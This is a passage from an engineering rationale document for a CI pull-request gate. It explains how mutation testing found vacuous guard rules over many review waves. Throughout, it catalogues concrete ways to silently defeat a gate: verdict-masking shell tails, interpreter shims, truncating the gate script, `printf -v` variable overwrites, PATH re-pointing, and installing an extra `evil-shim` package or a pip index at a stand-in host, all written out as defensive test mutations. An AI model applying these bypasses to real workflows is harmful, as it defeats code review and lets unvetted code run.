made the first version of three separate guards vacuous.

A full `--all` run is 64 checks. With 49 it took about 100 seconds, of which the branch-scope *suite*
(`tests/test_branch_scope.py`) is about 14. A typical docs-only selection is about 7 seconds, most
of it the two checks that then ran on every change: `release_refs`, which reads every tracked text
file (about 3), and `agent_tooling`. Measured 2026-10-11, with twenty-five checks then, on a workstation where every
one ran, because no optional dependency was missing; a machine blocked on one (`docgen_suite` or
`harness_suites`) reports it rather than counting it, and its total is lower.

The seven always-run checks added since: `private_refs` (one `git grep` of the private-tree
citations) takes under a second, `dockerignore` about three (measured 2026-11-10),
`api_version_pins` (`bump_api_version.py --check`) about one (measured 2026-11-24),
`do_not_rules` under a second (measured 2026-11-29), `mirror_safety` (one pass over every
tracked text file, line breaks joined) about 16 seconds (measured 2026-12-19),
`docs_entry_paths` about one (measured 2026-12-19), and `helper_imports` (it parses every
`.py` file) about three (measured 2026-12-24).

Verified by `tests/test_pr_gate.py` (1039 checks, throwaway repos, no network; it passes in a
detached worktree too, because `skill_manifest` resolves this repo to the checkout it runs in),
which drives the verdict rather than the helpers. Every mutation below is confirmed to fail the
suite: a prefix trigger loosened to a substring match, a two-dot diff, a runtime failure
reclassified as advisory, a gating failure that still exits 0, a missing dependency counted
as a skip or relabelled `SKIPPED`, the unclaimed-suite check blinded or its new suite left
unclaimed, the silent-failure section dropped, an advisory flipped to gating, `run_sequence`
short-circuiting, a drifting CumulusCI pin, an emptied trigger list, a usage error exiting 1,
a dropped Python floor, a dropped requirements pin, renames collapsed to the destination
only, the per-check timeout removed, advisory output truncated from the tail again, the
dependency probe reverted to `find_spec` or to a shallow `cumulusci` import, either
`git status` return code left unchecked or the drift one downgraded from a tool error to a
verdict, an unspawnable command left to escape as a traceback, `git()` narrowed back to
`FileNotFoundError` or no longer dying on a non-zero exit, a raw `subprocess.run` reintroduced
outside the three guarded functions, a timeout reclassified as a tool error — which matters because a failed `git status` returns
empty stdout, indistinguishable from a clean tree, so it would drop uncommitted paths from
the selection and, in the CCI-reference check, report "no drift" and pass — `--untracked-files=all`
dropped, the setuptools co-requirement dropped or emitted after the package that needs it,
a directory claim swallowing shell suites again, `pyproject.toml` removed from either
pytest-driven check's triggers, each of the trigger lists the matrix had then (forty-seven) narrowed back off an input its
check reads or a script it runs, and each of the four read-enumeration shapes stopped being recognised (directory
arguments unexpanded, rooted single segments unseen, chain prefixes unfiltered, a root
directory counted as a read). The rest of the corpus — the figure given below, counted
once — breaks the CI workflow instead of the driver, all killed, in eleven families. The families are
what the rules cover; the parenthesised shapes are the
ones actually mutated, which is narrower — an earlier version of this list named `paths-ignore:`,
`|| :` and `|| exit 0` as though they had been probed when only the rules mentioned them. Both of those
handler shapes *are* probed now, along with `|| sleep 0` and `|| printf ''`, which is how the
masking blacklist was found: `sleep` sat in the harmless-command whitelist while the masking
blacklist did not name it, so the two disagreed and a real verdict was discarded.
The job never runs (a `paths:` filter quoted and unquoted, `branches:`, `types:` narrowed,
`pull_request:` deleted from `on:`, an `if:` on the job — before *and* after the `steps:` list — or
on either step, quoted or bare, `if: false`, `if: vars.X`, a decoy job placed above the real one);
dependencies drift (a pin restated in place of `--requirements` in any of four
spellings, the `--requirements` call removed); the diff is empty (the clone made shallow, or
`SEL` neutralised to `--base HEAD` — in either local assignment *or* in the `$GITHUB_ENV` export,
which is the line the separate gate step actually reads, and the one a rule that looked only for
`SEL=…` assignments never saw); the environment is wrong (the Python floor dropped below the matrix);
untrusted input reaches the shell (`${{ }}` moved into a `run:` step in each of its three scalar
styles); either command is present but not run (echoed, inside a heredoc, behind a shell flag,
wrapped in `if …; then`, replaced by an inline trailing comment, or replaced by `--list`/`--help`,
whose exit codes are not verdicts); the command runs but its verdict is discarded (`|| true`,
`|| exit 0`, `|| echo`, `|| /bin/true`, `&`, `$( )`, `continue-on-error:`, `set -e`
dropped, `set +e` without a check, a trailing `echo` or `exit 0`, or `code=$?` replaced by
`code=0`, an `echo` that then `exit 0`s or shadows `python` as a function); the command is present,
unmasked, and never reached (`true || python …`, `false && python …` — for either the gate or the
checker, and for either `set --` line, since a skipped argument list supplies neither `--pr` nor
`--no-fetch` while leaving both flags visible on the line; or the shell simply ends first, either on
the same line as the command — `exit 0; python …` — or on an earlier line of the step, which no
per-line rule can see); the command runs and is not the program (`python` redefined as a shell
function, or `PATH` re-pointed by a bare assignment, on the invocation line or above it, in the step
or appended to `$GITHUB_PATH` for a later one; the script truncated by a redirection or restored to an
older revision by `git checkout`; the script passed as *data* to `python -c`. `alias`, `hash -p` and
`export PATH=` are refused too, but by *controls inside the suite* rather than by a corpus mutation —
a distinction worth keeping, since a control asserts a predicate's answer and a mutation asserts the
whole file's verdict); the checker is defanged
(backgrounded with `&`, so `$?` is the fork's status and the
real script still runs and still reports success; `--pr` stripped, or left only in an `echo` beside a real
argument list; the retry loop widened to swallow a verdict or stripped of its condition; the step
moved off `pull_request`; the retry loop replaced by a one-shot that captures `$?` and never
exits with it; `--no-fetch` dropped, which reinstates an unauthenticated `git fetch` that passes on
a public repo and fails on a private one; the fork branch's condition made always-true, which sends
every PR down the path that has no `--pr` and so loses STACKED while the flag survives, unreachable,
in the `else`); and the step is present but reinterpreted (`shell: "cat {0}"`, which makes the runner
print the script instead of executing it, at step level or as a job-wide `defaults.run.shell`; a step
`env:` re-pointing `SEL`; the base ref rewritten to `HEAD` upstream of a correctly-pinned `SEL`).
Plus the two that remove the guard itself: the workflow dropped from
this check's own triggers, and the file deleted.

*Correct* edits are confirmed to be accepted too, because a rule that fires on a legitimate change
is a rule someone deletes. Six are asserted by controls inside the suite — a re-raising handler
(`|| { echo "::error::…"; exit 1; }`), a trailing `echo "::notice::"`, a progress `echo` before the
call, `--no-fetch` moved onto the invocation instead of the argument list, a `types:` filter that is a
*superset* of the default three, and a `git rev-parse` written with any of the four redirection
spellings the rule permits. Two of those six had no control until a review went looking: the superset
`types:` passed only because the live workflow happens to carry one, and the `::notice::` only because
the annotation alternation names it — "separately confirmed" was, for those two, a claim about a
coincidence. Forty-seven more are applied to the real workflow by a second harness (below), which is a
different question from a control: it asks whether the *file* still passes after the edit, not whether
one predicate does. A seventh used to be "a second job that carries its own `if:`" — the
one-job rule below retired it, and the entry is named rather than deleted because the cost of that
rule is exactly this: a second job now needs the rule updated, and a reader who finds the old claim
in a diff should know it was withdrawn deliberately.

The doubled shapes are there because **a hundred and seventy-eight of these guards were vacuous on the first
attempt**, in twenty-five waves of 7, 5, 26, 2, 14, 3, 3, 6, 5, 2, 1, 6, 8, 11, 6, 9, 2, 5, 12, 4, 5, 7, 7, 11 and 11 — each wave a narrower version
of one mistake, and each found *after* the previous wave's fix was reported complete. Not every wave
gets a paragraph below, and the paragraphs skip two of the tally's terms: the numbers count waves,
the prose keeps the instructive ones, and two of the small waves appear only in the count.

The first seven tested that a string appeared *somewhere* rather than
that
the job *did* something. Deleting the gate step left its name on the `--requirements` line;
deleting it and leaving a `# TODO` comment defeated the narrower replacement; the branch-scope
rule never excluded comments at all; flipping `fetch-depth: 0` to `1` passed because a comment
two steps below still said `fetch-depth: 0`; and removing `--pr` passed because the fork branch
*echoes* the words "needs `--pr`" while explaining its own absence — which is the useful
correction to the obvious lesson, since that string is neither a comment nor inert-looking. It
is executed, and still proves nothing. The rules now ask where a token appears, not whether. (Two of
the seven are the round-3 pair described below — a guard made conditional on the token it guards, and
`--no-fetch` — which the prose used to describe without counting.)

The next five were the same insight one step further, and they are the reason `executes()` exists:
being *inside* a `run:` body is not the same as running. `echo python scripts/ai/pr_gate.py`
executes a line and runs nothing; `python scripts/ai/pr_gate.py ${SEL} || true` runs the gate and
throws its verdict away; `continue-on-error: true` lets the step fail and the job pass, and lives
outside `run:` entirely, so no rule reading run bodies could ever have seen it. `executes()` answers
the narrower question — is this the command, and does its exit status still reach the job — by
taking the first word of each shell segment (split on `&&`, `||`, `;`, `|` and a bare `&`, outside
quotes; `echo`, `printf`,
`:`, or `true` there means the script is an argument) and rejecting masking in the text that
*follows* that segment, so a cleanup like `rm -f log || true; python …` is still accepted.

**Twenty-six retired the approach rather than extended it.** A line-scoped rule cannot
see the step around a command, and that is where most ways to neutralise one live — so the two
load-bearing steps are read as steps and pinned to a single permitted shape each. For the gate step
that shape is `name` and `run` and nothing else (bar `timeout-minutes`, `shell` and `id`, which cannot
make a failure pass): no `if:`, no `continue-on-error:`, `set -euo pipefail` first, exactly one command
executing the gate, only bare `echo`s around it. The branch-scope step does carry an `if:` and an
`env:` — it has to, since it runs only on `pull_request` and reads the PR number — so for that one the
pin is on the *values*: the condition, the four environment keys and the control-flow sequence are each
fixed, which is why an inserted branch or a falsified condition fails. The `on:` block must contain `pull_request:` and no filter that could skip a PR the default would
have run — a `types:` superset of the default three is allowed, anything else is not; the gate job may carry
only keys that cannot stop it running; `SEL` may only be `--all` or `--base ${BASE}`; and the
checker's `$?` must be captured on the line after it runs. That is a whitelist, deliberately: a
blacklist has to imagine every way to break the job, a whitelist only has to describe the one way it
may work.

**The last fourteen are the reason those whitelists are now read from a parse rather than matched as
text**, and they are the most instructive of the waves, because the whitelist was the right
idea implemented against the wrong representation. A whitelist of *keys* enforced by a regex over
unquoted keys is not a whitelist: `"continue-on-error": true` slipped through it, and so did every
key the regex did not name — `shell: "cat {0}"`, which makes the runner print the script instead of
running it, at step level or as a job-wide `defaults.run.shell`; a step `env:` re-pointing `SEL`. A
whitelist of *job* keys enforced by "the text between `jobs:` and the first `- name:`" is not one
either: `if: false` appended after the `steps:` list lands outside that window, and a decoy job above
the real one collapses it entirely. So the workflow is now parsed — a short stdlib block-YAML reader,
because this suite declares no dependencies and the check that judges the workflow must not be the
one that reports MISSING-DEP and skips — and the parser **refuses** what it cannot model (flow-style
steps, anchors, aliases, duplicate keys, tabs) rather than reading past it, since a step whose keys
are invisible satisfies "only these keys" by having none. Two rules also moved from spelling to
property in the same pass: the gate's invocation is no longer pinned to one literal line but to
"exactly one command *executes* it", and `--no-fetch` need only reach the checker rather than arrive
via `set --`. Both changes were forced by finding that the literal versions rejected correct edits.

The cost of a whitelist is that a legitimate edit to those two steps must update the rule —
acceptable for two steps whose purpose is to be hard to defang, and the six accepted edits listed
above are what keeps that cost honest.

**The last three moved the same question from the line to the step.** `foreground()` asked whether a
*conditional* predecessor could skip the command, which is not the only kind: `exit 0; python
…pr_gate.py ${SEL}` needs no condition, and an `exit 0` on an earlier line of the branch-scope step
leaves every assertion about the checker below it — invoked, `$?` captured, fork branch guarded,
`--no-fetch` supplied — satisfied and unreached. Reachability is a property of the whole step, so a
predecessor that ends the shell now stops the scan, and both load-bearing steps additionally assert
that nothing at their own indentation exits. Nesting is what makes an exit conditional, which is why
the retry loop's own `exit 2` and the single-line `if …; then exit …; fi` are still accepted.

**The last six moved from the line to the segment, and from the command to the program.** Every rule
so far exempted the *line* carrying an invocation once it found the invocation on it, which leaves the
rest of that line unread: `python() { return 0; }; python …pr_gate.py ${SEL}` satisfies "one command
executes the gate" while bash calls a function that returns 0. The branch-scope step had no
per-segment rule at all, so a shim could sit anywhere in it. Shadowing has too many spellings to
enumerate, so both steps are now whitelisted segment by segment against the handful of commands they
exist to run — and a first attempt whitelisting command *words* was itself defeated three times out of
five by its own author before shipping: `python` admits `python -c '…' scripts/ai/pr_gate.py`, which
reads the gate as data; `echo` admits `echo -n > scripts/ai/pr_gate.py`, which truncates it; and a
permitted `echo` can carry a command substitution. So a command taking a subcommand is pinned to the
subcommand (`git fetch`), a conditional to a *test* rather than an arbitrary command, `python` to one
of the two scripts, and neither step may redirect or substitute at all. Segmentation also had to
become quote-aware in the same pass: both steps `echo` strings containing `;`, and a naive split
invents a segment whose first word no whitelist could recognise.

**The last five moved from the program to its arguments — and, twice, to whether the line is a
command at all.** Pinning what runs says nothing about what it is told to do: `python
…check_branch_scope.py --base HEAD --head HEAD --no-fetch` never expands `"$@"`, so every `set --`
form stays in the file, permitted and unused, while the checker compares HEAD with itself and exits
clean; the gate has the same shape with `${SEL}`. `set` had also been filed under *harmless*, which is
the mistake this suite had just fixed for `git` and `python` — a builtin whose arguments decide what
runs is not harmless, and one appended `set -- --base HEAD --head HEAD --no-fetch` leaves every
earlier assertion true. So the `set` forms and both invoking segments are now pinned. The other two
are about segmentation rather than whitelisting, and they invert an assumption this file used to state
outright: that not modelling backslash escapes was *conservative* because it sees more segments than
bash does. Seeing more segments manufactures a command — `echo disabled\; python …pr_gate.py ${SEL}`
is one echo, and the invented second segment is an invocation nothing runs. A heredoc does the same
thing from the other end, turning the lines after it into data that every rule here still reads as
commands. Both are now refused workflow-wide rather than modelled, which costs nothing because the
file contains neither.

**The last two are about what a line *is* before any rule reads it.** Both whitelists above assume
the step is a script executed line by line, and neither the scalar style nor a prefix assignment was
checked. `run: >` folds the step into one line, so `set -euo pipefail` swallows the invocation below
it as positional arguments and the step exits 0 having run nothing — while every rule here still sees
two separate lines and passes. And `permitted()` accepted a segment whose *first* word was an allowed
assignment without reading the rest, so `code=0 eval 'python() { return 0; }'` passed as an
assignment while defining a shim: a prefix assignment is a command's environment, not a command.
Folded scalars are now refused (cheaper than modelling the fold, and the file uses none), and the
assignment forms are pinned like the `set` forms — whitespace-insensitively, because the first cut
rejected `attempt=$((attempt+1))`, a correct respelling.

The folded scalar carries the sharper lesson, though, and it is about the corpus rather than the
workflow: the mutation was **killed before the fix existed**, and by nothing that was guarding
anything. Five controls splice fixtures onto the real gate step's text, so changing its scalar
indicator broke *them*, not a rule — the substantive assertions all passed, exactly as the review
said. A kill by fixture breakage is indistinguishable from a kill by a guard in the summary line, and
had those five controls been synthetic like most of the others, the fold would have sailed through a
green sweep. So "N/N killed" is worth even less than the earlier lesson implies: it is evidence about
the sweep *and* about how incidentally its fixtures are coupled to the artifact.

**The last one is the round-6 mistake at job scope.** Every rule so far was scoped to the step it
protects, and the job's six steps share one working tree: `echo 'import sys; sys.exit(0)' >
scripts/ai/pr_gate.py` in the install step leaves the pinned gate command exactly as written and makes
it a no-op. So do five more — `sed -i` naming the script and `sed -i` through a glob, `cp /tmp/stub.py
scripts/ai/pr_gate.py` and a `cp` into the directory that names nothing, and
`pip install ${reqs} evil-shim`. Four of those six shapes survived the previous round's suite (the two
that died are the subject of the paragraph below). The job is now whitelisted whole — the
six step names, the two pinned actions, a per-segment vocabulary for all four `run:` steps, and
redirection targets restricted to the GitHub-provided files and `/dev/null` — which is the same
whitelist discipline one level up. The level *above* the job was already closed in an earlier round: a
workflow-level `defaults.run.shell` and a workflow-level `env` both die to the rule that no `defaults`
or `env` may sit above the job, which is what a self-sweep of the new rules confirmed rather than
extended.

Two of those six shapes also **died before the fix existed, and for the wrong reason** — the second
instance of the round-8 lesson in as many rounds. `sed -i … scripts/ai/pr_gate.py` and `cp /tmp/stub.py
scripts/ai/pr_gate.py` both failed "exactly one step runs the gate", because *naming the script* in
another step made that step look like a second gate-runner. Spelled to name nothing — a glob, and a
copy into the directory — both sailed through. A mutation that dies for a reason unrelated to its
property is worse than no mutation, because it reports the class as covered.

**The last six are the identities-versus-inputs distinction.** Eleven rounds pinned *what* runs — the
commands, the steps, the actions — and none of them asked what those things were pointed at. Adding
`ref: ${{ github.base_ref }}` to a checkout that still has `fetch-depth: 0` checks out the base branch,
so the diff is the base against itself, the selection is empty, and the gate passes having chosen
nothing. `BASE: HEAD` in the install step's `env` does the same through the other door, leaving both
permitted `SEL` spellings untouched. Dropping `pull-requests: read` from `permissions` is quieter still:
`gh pr view` keeps working while the repo is public and stops the day it is private or mirrored, which
is a regression this workflow has already had once. So the action inputs, both steps' `env` mappings and
the token scopes are now pinned beside the identities.

Sweeping that rule found three more unpinned inputs, and they are worth separating by how bad they
are. `runs-on: self-hosted` moves the gate onto a machine the repository does not control, which
makes the verdict meaningless — a real hole. The job *name* is load-bearing for a different reason:
it is the string a branch ruleset matches, and that ruleset lives outside this repo. The consequence
was stated backwards here until #387's review caught it: a rename does **not** un-require the check.
The ruleset keeps requiring the old context, nothing publishes it, and it sits **Pending** on every
PR to a protected branch — so a rename fails *closed*, as a repo-wide merge outage rather than a
silent bypass. Verifiable rather than asserted: the ruleset stores the requirement as the literal
string `{"context": "Mechanical checks", "integration_id": 15368}` (`gh api
repos/<owner>/<repo>/rulesets/<id>`), so nothing about it changes when the workflow does. #387
demonstrated the identical end state by accident when a skip directive produced no run: required
context unreported, `mergeStateStatus=BLOCKED`. The bypass hazard has the opposite shape and is
covered separately below — a *second* job publishing the same name, because the requirement is
satisfied by the most recent check run bearing it. The concurrency group is the weakest of the three
and is pinned on principle rather than a demonstrated bypass — made constant, one PR's run cancels
another's, and a cancelled run is not a pass but it is also not a verdict. Naming which of the three
is which matters more than pinning all three, because a list of rules that does not say what each
one buys is how the vacuous ones survived this long.

**The last eight are the same lesson one level down: a whitelist of words is not a whitelist of
commands.** The job-scope vocabulary admitted `git` with the subcommands `fetch` and `rev-parse` and
never read their arguments, so `git fetch . "+HEAD:refs/remotes/origin/${BASE_REF}"` moves the base ref
onto the PR head *locally*; the ref export downstream is then honest about a name that now means HEAD,
and the gate diffs HEAD against itself. A segment whose first word was `echo` was trusted whole, so
`echo "$(cp /dev/null scripts/ai/pr_gate.py)"` empties the gate script with no redirection for the
redirection rule to see. Both refspecs and both verifies are now pinned by form, and command *and*
process substitution are refused in every segment except the one assignment that needs one.

The worst of the eight was found by a **local review pass, and it was live**: `printf -v SEL %s '--base
HEAD'`. `printf` sat in the harmless-by-word list, and `printf -v` writes a shell variable from its
argument list — so the line contains no `SEL=` substring, the rule pinning the two SEL spellings never
sees it, and neither does any assignment rule. Run against a real tree it produced exactly the false
green every one of these waves exists to stop: empty diff, every check skipped, exit 0. `printf` now has
its own branch that refuses `-v`, at both scopes.

The other four were narrower and none was live, which is worth saying plainly rather than inflating
them: `permitted()` still admitted `git` by subcommand, leaving the narrow rule looser than the
job-wide one about the very command it guards; the `!` filter dropped negation from *anywhere* in a
segment, so an "exact form" compare accepted `git fetch ! --no-tags origin …`; process substitution was
refused only incidentally, by the workflow-wide ban on `<` whose stated purpose is heredocs; and the
`env:` rule was filtered to the steps it pins, so a step outside the map could carry any env at all.
`git rev-parse --verify HEAD` belongs in this narrower group too — it verifies a ref nothing diffs
against, but an unresolvable base makes `pr_gate` exit 2, which is a red run and not a silent pass.

**The last eleven are one mistake with eleven addresses: a rule written against a *substring* rather
than against the thing it means.** Three were live. The cross-step write rule selected its subject set
by looking for `ref=` or `SEL=` in the line, so `echo "/tmp/shim" >> "$GITHUB_PATH"` was not a subject
of the rule that exists to stop exactly that — it re-points `python` for every later step. The retry
loop's control flow was pinned as a *set* of lines, so wrapping it in `if [ 1 = 2 ]; then … fi` kept
every pinned line present and ran none of them. And reachability was read per line *prefix*, so
`true; exit 0` ended the shell while every assertion about the checker below stayed satisfied.

The other eight are the same error at sites the first three fixes did not touch, and finding them
took asking the question the fixes implied rather than the one they answered — *where else is a rule
selecting its subject by substring, or covering one site of a class?* Five of the eight, the ones worth
naming: a GitHub workflow command needs
no redirection at all (`echo "::set-output name=ref::HEAD"` sets the pinned base-ref output through
stdout, a channel whose subject set cannot contain it by construction). `escapes_early` was applied to
two steps of four, though an `exit 0` atop the resolver empties the base ref just as fatally.
`STEP_KEYS` pinned two steps' keys, so the other two could still take `if: false` or `shell: cat`.
Nothing required the workflow to declare *one* job, so a decoy job could publish the required check
name. And `run_lines` had two copies, so fixing the inline-scalar blind spot in one left a step
spelled `run: id` invisible to the rule that finds the gate at all.

Two of the eleven were **self-inflicted and live**, which is the part worth keeping: they were holes in
rules written earlier the same round, found by a local review pass over the fix itself. `SUMMARY`
admitted a step-summary write by shape using `.*` inside the quotes — greedy and unanchored, so it
spanned an entire earlier command *including its own redirection*, and any line ending in a summary
echo was admitted whole. `escapes_early`'s block exemption keyed on the opener *keyword*, so
`if : ; then exit 0; fi` read as conditional. Both are now closed by the property rather than the
spelling: a line that hands a value to a later step must be a single segment, and an opener is only
exempt if it carries an actual test. The generalisable lesson is that a fix is a change to the rule's
*subject*, and the sweep that follows it only respells the instance — the class has to be enumerated
by hand, at every site, or the next round finds the same mistake at the address you did not visit.

**The fifteenth wave came from five reviewers reading in parallel, and its first finding was the
count itself.** Round 14 had made `EXPECTED` derive its per-step terms from the same iterables the
per-step loops walk — so silencing a loop lowered the expected total by exactly what it silenced, and
the invariant balanced. Measured: emptying the per-shell-step reachability loop, and emptying the
control-flow loop, each left the suite green. The count exists to catch a rule that stopped running,
and for the three loops that round introduced it could no longer do it. It is a hardcoded integer
again; a step added later fails two *named* key rules rather than drifting a total, which is the
right way for that edit to be refused.

Four more were controls that had stopped testing anything. Two restated a rule's condition inline
instead of calling it — a literal compared against a literal from the same source, which passes with
the rule narrowed or deleted — and two had been rewritten on the strength of a comment claiming `::`
was refused workflow-wide, which it is not: display-only annotations are admitted by design, so the
rewrite deleted the only coverage that the *new* `::` rule still accepts the handler this file calls a
correct edit. Both classes now go through the predicate they are about.

**The live hole in this round was produced by fixing a false rejection, and a probe aimed at the fix
found it before it shipped.** The re-raising handler `python … || { echo "::error::…"; exit 1; }` is
documented here as correct, and the segment-wise reachability rule had started rejecting it, so the
rule learned that a terminator after `&&`/`||` is conditional. That admitted
`|| { echo "::error::x"; exit 0; }` — reached only when the gate has *failed*, and then reporting
success. A loosening is where the next hole is, so each one now gets a mutation pointed at it, and a
conditional exit is exempt only if it re-raises (a non-zero literal, or the status it caught).

**And five of eight legitimate edits were being rejected, which nothing in the process was measuring.**
Raising the retry budget from 3 to 5, pinning an action to a commit SHA, adding `timeout-minutes`,
naming `shell: bash`, and writing a step summary from the gate step all failed the suite — the SHA
case being the sharpest, since it refused the *stronger* pin while admitting the movable tag, under a
message about the action patching the tree. The corpus only ever asked whether wrong edits fail, so
there is now a second harness asking whether right ones pass; a rule that fires on correct code is how
rules get deleted rather than fixed. Two of those five turned out to be a property asserted in two
places and fixed in one — the same class as the round before, one address further along.

**The sixteenth wave found four live false greens, and the widest of them was reached by following a
guard's own failure message.** The step-rename failure said "rename it in `JOB_STEPS` and `STEP_KEYS`
together" and named two of the *four* constants keyed on a step name. Do exactly that and the suite
goes green while `JOB_CONTROL` silently stops applying — and the count invariant does not notice,
because the renamed step leaves the control-flow loop (one check fewer) and joins the reachability
loop (one more). Two ordinary commits later, the first prescribed by the guard, the retry loop can be
neutered with the suite fully green. Every name-keyed rule now asserts that the name it keys on matched a
real step, which is the only reason a count invariant can be trusted at all.

The other three were shell and interpreter semantics believed rather than checked. A bare `exit`
was exempted as a re-raise on the belief that it inherits the failure just caught: it inherits `$?`
of the last command *run*, so `|| { echo "::error::x"; exit; }` — one character off the shape this
file documents as correct — printed the annotation and reported success. `subprocess` reports a
signal-killed child as a *negative* returncode, so the `max()` introduced one round earlier to rank
tool errors above verdicts ranked `-9` below `0` and reported an OOM-killed suite as a pass; it is
normalised to 2 in `run()` now, where every caller gets it. And the always-true-test reader knew only
`a = a`, so `[ 1 -eq 1 ]`, `[ 1 == 1 ]`, `[ -n x ]` and four more read as real conditions — enough to
hide an unconditional exit at the top of the branch-scope step.

Five rejections in the same wave were of edits that cannot hide anything: `python3` (the same
interpreter after `setup-python`), `set -euxo pipefail` (which still aborts on the first error, while
the failure message said it does not), `--quiet` on the pip self-upgrade, and two step reorders. Four
of the messages named the wrong rule, which is worse than naming none. Fixing the first two took four
addresses — the invocation pin and both command whitelists at both scopes — and the first attempt
fixed one of them, which is the class this file keeps relearning.

**The seventeenth wave found almost nothing but false rejections — twenty-six of them — and that is
the finding.** A rule that fires on correct code does not get fixed, it gets deleted, so a suite with
twenty-six of them is a suite on its way to being switched off. Most came from one cause: the same
shell vocabulary written out five times with three different contents, so `[[ … ]]` for `[ … ]` and
`while true` for `while :` were accepted by some rules and refused by others — the suite calling two
spellings equivalent in one place and an attempt to shim the interpreter in another. There is now one
definition of the test commands, one of the no-ops, and one of the loop openers. The same shape
explained the rest: `set -Eeuo pipefail` matched against `[a-z]`, which cannot see an uppercase `E`,
and was then reported as no longer aborting on the first error — bash confirms it does; `git rev-parse
--quiet --verify` refused for flag order, in a rule whose own comment *conceded* it rejected that
respelling (conceding a false rejection in a comment is not fixing it — the reader who hits it gets
the failure, not the comment); `--upgrade-strategy eager` read as an appended package because "every
trailing token starts with `-`" cannot tell an option's argument from a payload; and the job key
pinned under a message about check-run names, which come from `name:` and were pinned elsewhere
entirely. Twenty-two of thirty-three failure messages named no editable constant, and the two
catch-alls fired fourteen times between them.

The one hole this wave found in the *suite* was its third instance of a class fixed twice before:
a control loop that splices a mutation into the live workflow, so any edit that moves the anchor makes
the splice a silent no-op and the "mutant" is the real, clean file. Four cosmetic edits — a comment
above the job name, the job name quoted, the job key renamed — each made the suite report that it could no longer
reject `if: false`, `continue-on-error: true` and a swallowing `defaults.run.shell`: three mutations
nobody made, about a rule that still works. The remedy was already sitting next door, applied to five
sibling controls two rounds earlier.

And the loosenings this wave shipped came with probes, which paid for themselves immediately: two of
the eight fixes were live false greens of my own making. Reading `set` flags as a set admitted
`set -n`, which makes bash read the step without executing any of it — both required flags present,
every other rule satisfied, nothing run, exit 0. Canonicalising `true` to `:` was written
`(?:true|false)`, which mapped `while false; do` onto the pinned `while :; do` — a condition
canonicalised to its own opposite. Neither reached a commit. Loosening a rule is writing a new rule,
and a new rule gets swept before it ships.

**The eighteenth wave found five live false greens, two of them shipped by the wave before it, and one
sentence explains all five: a status this suite read as failure that bash reports as success.**
Reading `set` flags case-insensitively — done to admit `set -Eeuo pipefail`, which keeps a real
lowercase `e` — also admitted `set -Euo pipefail`, which has none: `-E` is `errtrace`, a valid option,
so the line ran clean and the gate step silently stopped aborting on error under a check whose message
says it does. `exit 256` was read as re-raising a failure, when bash truncates a status to eight bits
and exits 0. `sleep 0 && exit $?` ended the branch-scope step before its checker ran, because `$?`
hands on a failure only after `||`; after `&&` the predecessor succeeded and `$?` is 0. And
`--index-url=https://…` was accepted by a rule whose own comment listed that option as refused —
refused, it turned out, only in the space-separated spelling, because one word beginning with `-`
satisfied "every trailing token is an option".

The widest of the five is the most instructive, and it is a structural point rather than a bug:
**the masking rule was a blacklist in a file of whitelists** — nearly: the `printf` rule still refuses
`-v` by name, so "a file of whitelists" is the direction of travel and one rule short of a description.
It was written up here as the *last* one,
which was wrong at the time and worth recording as an error rather than quietly correcting: two more —
the `set` flag rule and pip's trailing-option rule — were also blacklists, and both were found to have
holes of precisely this shape a round later, and inverted for precisely this reason. "The last one" is
the kind of claim that stops you looking. `|| sleep 0` discarded the gate's
verdict because `sleep` sits in the harmless-command whitelist while the blacklist of handler commands
did not name it — two whitelists said "a command this step may run" and one blacklist said "nothing to
refuse", and the disagreement was the hole. It is now stated as the property instead: after a
verdict-bearing command, a `||` or `;` tail must end the shell non-zero, which the existing
`reraises()` already knew how to decide in every spelling. That single change also killed
`|| printf ''` and every other non-terminating handler, none of which any blacklist would have named.

Six false-rejection classes came with it, and five were the same *sweep* failure rather than five
distinct bugs: a helper written to stop a pin firing on a respelling (`python3` for `python`) had been
applied at one of the four places that compare an invocation to a pin. Fixing the cited line and
leaving its siblings is how a class survives being fixed, so all four now route through one call.
And the wave's own bookkeeping caught the last one: relocating a loop by four spaces of indentation
pulled six gate-step checks into its body, running each nine times. Nothing failed — the checks all
passed, nine times over — and the total-count invariant is the only thing that noticed.

**The nineteenth wave is the first whose findings were mostly not about the workflow at all, and that is
the finding.** Nine of its twelve live false greens mutate `pr_gate.py` — the script the workflow runs —
and every probe harness up to this point could edit the YAML and almost nothing else (the round-1/2
file reaches `pr_gate.py` for a single trigger-list mutation, and that is the whole of it). A guard suite of 443 checks had grown
around one artifact while the artifact it protects had moved: selection, claim accounting and check argv
all decide whether anything runs, and all three sat outside every sweep. `git diff … -- ":!tests/"`
reported a clean `tests/` tree, so editing this very file selected nothing; `pytest --collect-only`
walked the suites, reported what it found and exited 0; and deleting a whole check left its suite silent
while discovery still printed "none unclaimed".

That last one had a cause worth naming, because no rule could have caught it. `CLAIMED_SUITES` restated
the same paths that `CHECKS` already named, and nothing required the two lists to agree — so "some check
runs this suite" and "this suite is accounted for" were independent facts, and three separate mutations
lived in the gap between them. It is derived from `CHECKS` now, which is not a new rule but the deletion
of the possibility: a path stops being claimed in the same edit that stops running it. The reviewed set
of *deliberate* exclusions is pinned in the test instead, because "we decided not to gate this" is a
decision, and the only mechanism that puts a decision in front of a reviewer is a diff they have to read.

The other three were the same shape as the wave before, in the two places it had been fixed by
blacklist. `set -teuo pipefail` kept the required `e` and `u`, so the flag rule passed it, and `-t` makes
bash execute one command and exit — the `set` being that command, the step reported success having never
run the gate. The pip tail had been repaired by naming payload options and splitting on `=`, which closed
`--index-url=URL` and left `-ihttps://evil/simple`, the glommed short form of the same option, plus
`--no-index`, `--user`, `--trusted-host=` and every other option nobody had thought of. Both are
whitelists now. Enumerating what may not happen requires knowing every flag bash and pip will ever have;
enumerating what may happen requires knowing what this workflow does, which is one install of one pinned
requirement list and a `set` line that turns on errexit.

**The twentieth wave is four spellings of one question the tail rule never asked.** Having inverted the
blacklist into "a `||` or `;` tail must end the shell non-zero", the rule then looked for the first
segment whose command was `exit` and answered on that alone — never asking whether bash *reaches* that
exit, or whether `$?` still holds the verdict when it gets there. So four tails containing a real `exit`
ended the step 0, all four confirmed in bash:
`|| echo "::error::gate failed"; exit $?` (by then `$?` is the echo's zero), the same thing inside the
documented brace group, `|| true && exit $?` (the operator beside the terminator is `&&`, so the exit is
reached only when the *handler* succeeded), and `|| { echo …; if false; then exit 1; fi; }` (a real
`exit 1`, never executed). The first is the one to remember: it differs from the handler this file
documents as *correct* only in a brace group, and reads like an improvement on it — "propagate the real
status" rather than hardcoding 1. A reviewer nodding along would approve it.

The walk now tracks reachability and staleness together, and one distinction it had collapsed turned out
